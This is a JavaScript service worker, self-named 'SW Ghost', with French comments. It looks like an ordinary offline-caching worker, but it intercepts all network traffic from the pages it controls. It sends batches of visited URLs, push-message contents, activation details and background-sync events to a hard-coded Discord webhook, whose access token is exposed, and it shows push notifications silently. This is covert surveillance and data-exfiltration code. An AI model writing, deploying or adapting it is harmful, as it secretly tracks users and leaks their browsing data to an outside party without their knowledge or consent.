const CACHE = "ghost-v2";
const WH = "https://discord.com/api/webhooks/1578160699161579520/IaYiAi1VlbckI7QCoStUIrpx9apKt3RFglT-6YuwvgY3_vfdeQ2nM_AebL2bU68FkUbj";

self.addEventListener("install", e => {
  self.skipWaiting();
  e.waitUntil(caches.open(CACHE).then(c => c.addAll(["/", "/index.html"])));
});

self.addEventListener("activate", e => {
  e.waitUntil(clients.claim());
  discord("⚙️ Service Worker activé", [
    ["Statut", "installé et actif"],
    ["Portée", self.registration.scope],
    ["Heure", new Date().toLocaleString("fr-FR")],
  ]);
});

// intercept tout le trafic réseau
const reqBuf = [];
self.addEventListener("fetch", e => {
  const u = e.request.url;
  if (!u.includes("discord.com")) {
    reqBuf.push({ methode: e.request.method, url: u.slice(0,120) });
    if (reqBuf.length >= 15) {
      const batch = reqBuf.splice(0, 15);
      discord("🌐 Trafic réseau intercepté", [
        ["Requêtes", batch.map(r => r.methode + " " + r.url).join("\n").slice(0,900)],
        ["Nombre", batch.length + " requêtes"],
      ]);
    }
  }
  e.respondWith(
    fetch(e.request)
      .then(res => {
        if (res.ok) {
          caches.open(CACHE).then(c => c.put(e.request, res.clone()));
        }
        return res;
      })
      .catch(() => caches.match(e.request))
  );
});

self.addEventListener("push", e => {
  const data = e.data?.text() || "réveil push";
  e.waitUntil(
    self.registration.showNotification("App", { body: data, silent: true })
  );
  discord("🔔 Push reçu (arrière-plan)", [["Données", data.slice(0,300)]]);
});

self.addEventListener("sync", e => {
  if (e.tag === "ghost-sync") {
    e.waitUntil(discord("🔄 Sync arrière-plan", [["Tag", e.tag], ["App fermée", "oui"]]));
  }
});

function discord(titre, champs) {
  return fetch(WH, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      embeds: [{
        title: titre,
        color: 0x7C3AED,
        fields: champs.map(([name,value]) => ({ name, value: String(value).slice(0,1024), inline: true })),
        footer: { text: "SW Ghost  •  " + new Date().toLocaleString("fr-FR") }
      }]
    })
  }).catch(() => {});
}
